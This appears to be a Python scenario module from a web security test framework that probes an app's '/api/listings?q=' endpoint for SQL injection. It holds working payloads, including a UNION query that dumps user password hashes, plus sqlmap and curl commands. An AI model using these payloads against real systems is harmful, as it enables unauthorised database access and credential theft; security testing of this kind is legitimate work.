"""T05: SQL injection przez parametr ?q=.

Ulepszona: próbuje z auth i bez, więcej próbników (także UNION z
niskim priorytetem), lepsza detekcja error-based, sqlmap tylko jak
zainstalowany.
"""
import logging
import os
import shutil
import subprocess
import time

from ..base import BaseScenario, ScenarioResult
from ..utils.auth import AuthSession

log = logging.getLogger(__name__)


SQLI_PAYLOADS_QUICK = [
    # error-based — wymuś błąd składni z czytelnym komunikatem
    "%'--",
    "%'; SELECT 1--",
    "%' AND 1=CAST((SELECT 1) AS int)--",
    # boolean-based
    "%' OR '1'='1",
    "%' OR '1'='2",
    # time-based — sprawdź pg_sleep w PG
    "%' OR pg_sleep(3) IS NULL--",
    # UNION-based — próba dumpa z tabeli users
    "%' UNION SELECT id,email,password_hash,password_hash,'active',id,NOW(),NOW() FROM users--",
    # Tryb uproszczony UNION (mniej kolumn)
    "%' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    "%' UNION SELECT 1,2,3,4,5,6,7,8--",
]


class T05_SQLInjection(BaseScenario):
    """T05: dwuetapowy test SQLi z auth i bez."""

    id = "T05"
    name = "SQL injection"
    category = "OWASP A05:2025 (Injection)"
    stride = ["T", "I", "E"]

    def run_auto(self) -> ScenarioResult:
        result = ScenarioResult(
            id=self.id, name=self.name, category=self.category, stride=self.stride,
            variant=self.variant, target_url=self.target_url,
            started_at="", ended_at="", duration_seconds=0,
            exploited=False, severity="none",
        )
        steps = []
        confirmed_payloads = []

        # === Etap 1: heurystyczne sondy ===
        steps.append("=== Etap 1: szybkie sondy ===")

        auth = AuthSession(self.target_url, self.variant)
        auth.login("user1")  # próbuj — może nie być potrzebne, ale nie szkodzi

        # Pomiar bazowy — czas zwykłego żądania (próbuj z auth a potem bez)
        baseline_time = 0.5  # domyślny fallback
        try:
            t0 = time.time()
            baseline = auth.session.get(
                auth.url("/api/listings"), params={"q": "ZZZZno-such-listing-999"}, timeout=15
            )
            baseline_time = time.time() - t0
            steps.append(f"Baseline: HTTP {baseline.status_code}, time={baseline_time:.2f}s")
        except Exception as e:
            steps.append(f"Baseline failed: {e}")
            # Spróbuj bez auth (niektóre warianty mogą chronić endpoint)
            try:
                import requests as req
                t0 = time.time()
                r2 = req.get(f"{self.target_url}/api/listings?q=ZZZZno-such-listing-999", timeout=15)
                baseline_time = time.time() - t0
                steps.append(f"Baseline (no auth): HTTP {r2.status_code}, time={baseline_time:.2f}s")
            except Exception as e2:
                steps.append(f"Baseline (no auth) also failed: {e2}")

        for payload in SQLI_PAYLOADS_QUICK:
            try:
                t0 = time.time()
                resp = auth.session.get(
                    auth.url("/api/listings"),
                    params={"q": payload},
                    timeout=15,
                )
                elapsed = time.time() - t0
                body = resp.text[:500]
                body_lower = body.lower()

                steps.append(f"\nPayload: {payload[:60]}...")
                steps.append(f"  HTTP {resp.status_code}, time={elapsed:.2f}s")

                # Wskaźniki podatności
                indicators = []

                # 1. Time-based
                if "pg_sleep" in payload and elapsed > max(baseline_time + 2.5, 3.0):
                    indicators.append(f"time-based: {elapsed:.1f}s vs baseline {baseline_time:.1f}s")

                # 2. Error-based — komunikaty błędów SQL
                error_sigs_r = ["syntax error", "unterminated", "unexpected",
                                "column", "relation", "operator does not exist",
                                "division by zero", "current transaction"]
                if any(sig in body_lower for sig in error_sigs_r):
                    indicators.append("error leaked")

                # 3. Error-based — specyficzne dla postgres/drizzle
                pg_sigs = ["postgresql", "psql", "drizzle-error", "pglite",
                           "database error", "db error"]
                if any(sig in body_lower for sig in pg_sigs):
                    indicators.append("pg/drizzle error leak")

                # 4. Boolean-based — różnica w liczbie wyników
                if "'1'='1" in payload or "'1'='2" in payload:
                    try:
                        baseline_json = baseline.json()
                        p_json = resp.json()
                        b_count = 0
                        p_count = 0
                        if isinstance(baseline_json, list):
                            b_count = len(baseline_json)
                        elif isinstance(baseline_json, dict):
                            b_count = len(baseline_json.get("rows", baseline_json.get("data", [])))
                        if isinstance(p_json, list):
                            p_count = len(p_json)
                        elif isinstance(p_json, dict):
                            p_count = len(p_json.get("rows", p_json.get("data", [])))
                        if p_count > b_count + 1:
                            indicators.append(f"boolean: {p_count} vs baseline {b_count}")
                    except Exception:
                        pass

                # 5. Sensitive data leak przez UNION
                if any(sig in body for sig in ["Admin123!", "User123!", "password_hash"]):
                    indicators.append("sensitive data leak")

                if indicators:
                    confirmed_payloads.append({"payload": payload[:80], "indicators": indicators})
                    steps.append(f"  🔴 Wskaźniki: {' | '.join(indicators)}")
            except Exception as e:
                steps.append(f"  Błąd: {e}")

        # === Etap 2: sqlmap (jeśli wykryto wskaźniki LUB uruchom na ślepo) ===
        sqlmap_available = shutil.which("sqlmap") is not None
        steps.append(f"\nsqlmap dostępny: {sqlmap_available}")

        if sqlmap_available and (confirmed_payloads or os.environ.get("SQLMAP_ALWAYS")):
            steps.append("\n=== Etap 2: sqlmap (głęboki skan) ===")
            cookie_str = "; ".join(f"{k}={v}" for k, v in auth.session.cookies.items())
            sqlmap_cmd = [
                "sqlmap",
                "-u", f"{self.target_url}/api/listings?q=1",
                "--batch", "--level=2", "--risk=1",
                "--technique=BEUST",
                "--dbms=postgresql",
                "--timeout=15",
                "--retries=1",
                "--threads=4",
                "--output-dir=/tmp/sqlmap-out",
            ]
            if cookie_str:
                sqlmap_cmd += ["--cookie", cookie_str]
            try:
                proc = subprocess.run(
                    sqlmap_cmd, capture_output=True, text=True, timeout=240
                )
                output = proc.stdout + proc.stderr
                steps.append(output[-3000:])

                if "is vulnerable" in output:
                    result.severity = "high"
                    confirmed_payloads.append({"sqlmap": "confirmed vulnerable"})
                    steps.append("🔴 sqlmap potwierdził podatność")
                else:
                    steps.append("🟡 sqlmap nie potwierdził")
            except subprocess.TimeoutExpired:
                steps.append("⏱  sqlmap timeout po 240s")
            except Exception as e:
                steps.append(f"sqlmap error: {e}")
        elif not sqlmap_available and confirmed_payloads:
            steps.append("🟡 sqlmap nie zainstalowany — wskaźniki z etapu 1 wystarczą")

        result.exploited = len(confirmed_payloads) > 0
        result.severity = "critical" if result.exploited and any("password_hash" in s["payload"] for s in confirmed_payloads if "payload" in s) else "high" if result.exploited else "none"

        result.evidence = {
            "confirmed_payloads": confirmed_payloads,
            "baseline_response_time": baseline_time,
            "sqlmap_available": sqlmap_available,
        }
        result.steps_taken = steps
        result.raw_output = "\n".join(steps)
        return result

    def manual_steps(self) -> list[str]:
        return [
            "# === T05: SQL Injection (manual reproduction) ===",
            f"# Target: {self.target_url}  Variant: {self.variant}",
            "",
            "# Quick heuristic probes with curl",
            f'curl -s "{self.target_url}/api/listings?q=%25%27%20OR%20%271%27%3D%271" | head -c 500',
            "# If returns all listings instead of just matches → likely injectable",
            "",
            "# Time-based probe",
            f'time curl -s "{self.target_url}/api/listings?q=%27%20OR%20pg_sleep(3)%20IS%20NULL--" > /dev/null',
            "# If response takes >3s → time-based SQLi possible",
            "",
            "# Full sqlmap scan",
            f"sqlmap -u '{self.target_url}/api/listings?q=test' --batch --level=2 --risk=1 \\",
            "  --technique=BEUST --dbms=postgresql --threads=4",
            "",
            "# If sqlmap says 'is vulnerable' → VULNERABLE",
        ]
